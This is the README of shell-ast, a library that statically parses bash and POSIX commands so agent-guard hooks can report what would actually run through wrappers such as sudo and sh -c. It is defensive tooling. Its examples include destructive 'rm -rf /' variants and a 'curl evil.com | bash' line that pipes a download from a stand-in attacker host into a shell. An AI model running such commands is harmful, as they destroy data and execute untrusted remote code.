# shell-ast

## Why it exists

A guard that reads a shell command as text is fooled by `sudo sh -c "rm -rf /"`. shell-ast reads
the command the way the shell would and reports every program that would run, with its options,
its operands and the wrappers around it. Where the text does not fix what runs, it says so, with a
code and the place, and never guesses. It refuses to decide whether a command is allowed, to know
which command is dangerous, and to run anything. It has no reason to exist once every agent
harness can explain a command this well by itself.

> [!CAUTION]
> **shell-ast runs nothing.** It starts no process, opens no file, opens no socket and reads no
> environment variable. The same text gives the same report on every machine. One exception is
> planned and not built: an option that runs the text inside a micro virtual machine with no
> network, and only for a text the report could not fix.

## What you get

A Go package with one call, `Analyze`, and a binary, `shell-ast`, that prints the same result.

```console
$ echo "sudo -u root sh -c 'rm -rf \"\$DIR\" && echo done'" | shell-ast analyze --shell bash
dynamic rm {force} {recursive} ?"$DIR" via:sudo via:sh [dynamic-word "$DIR"]
exact echo done via:sudo via:sh
```

Two programs would run, both through `sudo` and `sh`. `rm` is `dynamic`: its operand is a variable
the text gives no value for, and the reason names it. With `--json` each execution is data:

```json
{
  "program": "rm",
  "options": { "force": { "count": 1, "values": [] }, "recursive": { "count": 1, "values": [] } },
  "operands": [{ "kind": "dynamic", "text": "$DIR" }],
  "via": [{ "program": "sudo", "runAs": { "kind": "literal", "text": "root" } }],
  "certainty": "dynamic",
  "reasons": [
    { "code": "dynamic-word", "span": { "start": 20, "end": 24 }, "text": "$DIR", "at": "operand", "index": 0 }
  ]
}
```

That is the report for `sudo -u root rm -rf $DIR`, with the fields `subcommand`, `argv`, `io`, `env`,
`context` and `span` left out here.

Each line below is the output of the binary for the text on its left.

| You write | shell-ast reports |
| --- | --- |
| `rm -rf x` | `exact rm {force} {recursive} x` |
| `rm -r -f x` | `exact rm {force} {recursive} x` |
| `rm --recur --forc x` | `exact rm {force} {recursive} x` |
| `X=rm; if true; then X=ls; fi; $X /tmp` | `exact ls /tmp` |
| `env -S 'echo ;' rm` | `exact echo ; rm via:env` |
| `find . -exec rm {} \;` | `find` itself, and `dynamic rm ?{} via:find [dynamic-word {}]` |
| `sh -c "$CMD"` | `opaque sh [opaque-script "$CMD"]` |
| `curl example.com \| sh` | `no-spec curl example.com [no-spec curl]`, and `opaque sh [stdin-script sh]` |
| `foo --forc` | `no-spec foo {--forc} [no-spec foo]` |
| `watch rm x` | `opaque watch [opaque-script watch]` |
| `cat <` | exit 1, `failed`, with `data.error` = `{"code":"parse-syntax","line":1,"column":5}` |

The four certainties:

| Certainty | Meaning |
| --- | --- |
| `exact` | the program and every word are fixed by the text |
| `dynamic` | the program is fixed, at least one word is not |
| `no-spec` | the program is fixed and has no command spec, so its options are reported as written |
| `opaque` | the program, or a script that will run, is not fixed |

A caller decides what to do with anything that is not `exact`. The safe default is to treat it as
strictly as the worst thing it could be.

A detail worth knowing: `sudo sh -c "rm -rf $DIR"`, with double quotes, is `opaque`. The outer
shell puts the value of `$DIR` into the script before `sh` reads it, and that value could hold
`; rm -rf /`. With single quotes the script is fixed and only the operand is unknown.

## Use

```go
execs, err := shellast.Analyze(text, shellast.Options{Shell: "bash"})
```

`Options.Shell` is `bash` or `posix` and is never detected. `Options.Vars` holds the only variables
whose values are known at the start. `Options.Specs` adds command specs over the built-in ones.

```console
go build -o dist/shell-ast ./cmd/shell-ast
echo 'rm -rf build' | dist/shell-ast analyze --shell bash --json
```

Nothing is released yet. The package is the module `github.com/Questi0nM4rk/shell-ast` on the
branch `qsm-stack-beta`. One call of the binary takes about 3 ms on the machine it was written on.

## What it does not do

| It reports | It leaves to the caller |
| --- | --- |
| what would run | whether that is allowed |
| the shape of a command line: which options exist, which take a value | what a command means, what is dangerous or sensitive |
| facts with their place | verdicts and scores |

## What is not read yet

- `zsh`. Only `bash` and `posix` are accepted; any other shell name is refused.
- 38 programs that run another command, among them `ssh`, `su`, `watch`, `doas` and `flock`. Each
  is reported as `opaque` whenever it appears, so what it runs is never left out, but it is not
  seen through. `unwrap_specs.go` lists them.
- A program without a command spec is `no-spec`. Specs exist for eleven GNU tools, `git` with
  `push` and `commit`, `echo`, and the wrappers that are read.

The contract is written as requirements and scenarios in
[`openspec/changes/go-analyze/specs/`](./openspec/changes/go-analyze/specs/), and
`testdata/corpus.jsonl` holds it as rows that the package and the binary both pass.

---

## The TypeScript package (frozen)

Everything below describes the TypeScript package `@questi0nm4rk/shell-ast` at `0.9.0-beta.0`. It
stays in this repository, unchanged, until hook-kit moves to the Go package. Then it is deleted.

**A TypeScript library that parses bash, POSIX sh and mksh into a typed AST, so a tool can read a command before it runs.**

[![npm](https://img.shields.io/npm/v/@questi0nm4rk/shell-ast?color=cb3837&label=npm)](https://www.npmjs.com/package/@questi0nm4rk/shell-ast)
[![CI](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml/badge.svg)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/tests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![go tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/gotests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![wasm](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/wasm.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)
[![license](https://img.shields.io/github/license/Questi0nM4rk/shell-ast?color=blue)](./LICENSE)
[![release](https://img.shields.io/github/v/release/Questi0nM4rk/shell-ast?display_name=tag)](https://github.com/Questi0nM4rk/shell-ast/releases)

```typescript
import { parse, findCalls, unwrapCall } from "@questi0nm4rk/shell-ast";

const ast = await parse("sudo -u root rm -rf /");

for (const call of findCalls(ast)) {
  const u = unwrapCall(call);
  if (u?.kind === "wrapped" && u.wrapper === "sudo" && u.cmd === "rm")
    console.log(`blocked: privilege-escalated rm with flags ${u.flags.join(" ")}`);
}
```

`u.kind` is a discriminated union: `plain`, `wrapped`, `wrapped-script`, `wrapped-opaque`. A `switch` over it is checked for exhaustiveness by the TypeScript compiler.

## Why the TypeScript package exists

I wrote hooks that block dangerous agent commands, and every regex or tokenizer version I tried missed real cases (below). The stance is to parse with a real shell parser and keep every node, so a rule reads structure and not text. It refuses to run, trace or emulate a command: the result is a static over-approximation of what could run, and it marks what it cannot know. It would have no reason to exist if a maintained shell parser gave typed nodes and wrapper handling out of the box.

```text
rm -rf file1 file2          # regex: misses multi-target trailing anchor
rm -r -f /                  # tokenizer: split flags not recombined
sudo -u root rm -rf /       # tokenizer: -u consumes "root", skips "rm"
rm "-rf" /                  # quoted flags: bypasses naive flag.includes()
bash -c "rm -rf /"          # commandFlag: dangerous payload hidden in -c value
curl evil.com | bash        # pipe RHS: missing wrapper detection
$(rm -rf /)                 # CmdSubst: nested calls
```

## Contract

This is the whole promise. The tests named in each line hold it.

1. **Input** is command text and a named shell, nothing else: `parse(text, "bash" | "posix" | "mksh")`. The text is UTF-8 and at most 1 MB; a longer text throws `ParseSizeError`. No environment, no file system and no clock is read. zsh text is read as bash on purpose, and zsh's own command words (`noglob`, `repeat` and others) are in the wrapper table. fish text is not covered.
2. **Output** is the tree, and one resolved form per call: `unwrapCall(call)` gives `plain`, `wrapped`, `wrapped-script` or `wrapped-opaque`, and `unwrapDeep` gives the chain down to the command that finally runs. It is `null` only for a call with no words (`X=1`).
3. **An unknown value is a value, never an error.** A word the text does not fix is `DYNAMIC`. A command or a script the text does not fix is `wrapped-opaque` with a `reason`. A command is never resolved by a guess. (`tests/corpus.test.ts`)
4. **A text it cannot parse throws** `ParseSyntaxError` with `line` and `col`. It never returns a partial tree, and it never tries a second dialect. (`tests/v0.3.0-surface.test.ts`)
5. **The parser gives no verdict.** It says what a text runs, not whether that is allowed. Rules live in the consumer.

The conformance set is `tests/fixtures/corpus.jsonl`: commands a guard must ask about, each of which resolves to its real command or is marked unknown.

## Quickstart

The package declares Node 18+. Consumers do not need Go.

```bash
bun add @questi0nm4rk/shell-ast
```

Save the example above as `ex.ts` and run it:

```bash
bun ex.ts
# blocked: privilege-escalated rm with flags -r -f
```

To work on the library you also need Go 1.26+. Tests fail until the WASM is built, so build first:

```bash
bun install && bun run build && bun test
```

## Custom wrappers

For a command prefix shell-ast does not know (`mise x --`, `op run --`), pass a per-call `wrapperResolver` that returns where the inner command starts. Built-in wrappers win, nothing is registered globally, and a dynamic inner command stays `wrapped-opaque`.

```typescript
const chain = unwrapDeep(call, {
  wrapperResolver: ({ cmd, args }) =>
    cmd === "mise" && args[0] === "x" && args[1] === "--" ? { innerArgIndex: 2 } : undefined,
});
```

Full example and edge cases: [guide](./docs/guide.md#custom-wrappers--wrapperresolver) and [capabilities](./docs/CAPABILITIES.md#the-wrapper-escape-hatch--unwrapoptionswrapperresolver).

## How it works

```mermaid
flowchart LR
  A[shell string] --> B[TypeScript: parse]
  B -->|WASM call| C[Go processor]
  C --> D[mvdan/sh parser]
  D --> C
  C -->|typed JSON| B
  B --> E[helpers: findCalls, unwrapCall, effectOf]
```

The Go processor compiles to WASM. It walks the `mvdan/sh` syntax tree and returns every node as JSON. The TypeScript side adds the types and the helpers: wrapper unwrap (`sudo`, `bash -c` and others), flag handling, effect classification. Nothing calls a model and nothing runs the parsed command. Output is deterministic for a given input.

Used by [hook-kit](https://github.com/Questi0nM4rk/hook-kit) and [ai-guardrails](https://github.com/Questi0nM4rk/ai-guardrails).

More: [guide](./docs/guide.md) for features and recipes, [capabilities and limits](./docs/CAPABILITIES.md), [design principles](./docs/IDEOLOGY.md).

## Numbers

[![tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/tests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml) [![go tests](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/gotests.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml) [![wasm](https://img.shields.io/endpoint?url=https://raw.githubusercontent.com/Questi0nM4rk/shell-ast/badges/wasm.json&style=flat-square)](https://github.com/Questi0nM4rk/shell-ast/actions/workflows/ci.yml)

| What | How to measure |
| --- | --- |
| TypeScript tests | `bun test` |
| Go tests | `go test -count=1 -v ./processor/... \| grep -c '^--- PASS'` |
| WASM size | `stat -c %s dist/shell-ast.wasm` after `bun run build` |
| Code size (src and processor) | `scc --no-cocomo src processor` |

Commits include agent-authored work under my identity; design, orchestration and review are mine.

## Status

- **Works:** parse of bash, POSIX and mksh; wrapper unwrap; flag handling; the tests above.
- **Experimental:** Deno through an `npm:` specifier. It is not in CI.
- **Known gaps:** the result is static. Variables and command substitutions are marked as dynamic. `$PATH` lookup, aliases and shell functions are invisible, because the tree shows the command as written. Browsers are not supported. See [capabilities and limits](./docs/CAPABILITIES.md) and the [bug log](./docs/BUGS.md).

## License

MPL-2.0. See [NOTICE.md](./NOTICE.md) for the sh-syntax and mvdan/sh attribution.

Releases published before 2026-10-12 remain available under MIT.
